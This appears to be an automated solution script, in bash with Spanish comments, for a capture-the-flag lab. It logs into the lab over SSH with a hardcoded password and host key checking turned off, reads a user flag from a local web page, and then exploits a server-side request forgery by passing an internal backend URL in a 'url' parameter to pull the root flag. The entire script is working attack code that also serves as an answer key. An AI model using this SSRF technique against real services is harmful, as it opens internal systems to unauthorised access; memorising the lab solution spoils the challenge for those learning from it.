#!/bin/bash
# Script de solución automatizada. Requiere sshpass (apt install sshpass)

# Obtenemos el puerto expuesto desde el .env si existe, o usamos un valor por defecto
source ../.env 2>/dev/null || PORTOUT=2222

echo "[*] 1. Obteniendo la Flag de Usuario mediante acceso local..."
sshpass -p 'user1' ssh -o StrictHostKeyChecking=no -p $PORTOUT user1@127.0.0.1 \
    "curl -s http://127.0.0.1/" | grep -oP 'flag\{.*?\}'

echo "[*] 2. Obteniendo la Flag de Root explotando SSRF hacia el backend..."
sshpass -p 'user1' ssh -o StrictHostKeyChecking=no -p $PORTOUT user1@127.0.0.1 \
    "curl -s 'http://127.0.0.1/?url=http://10.42.7.20:5000/flag/flag.txt'"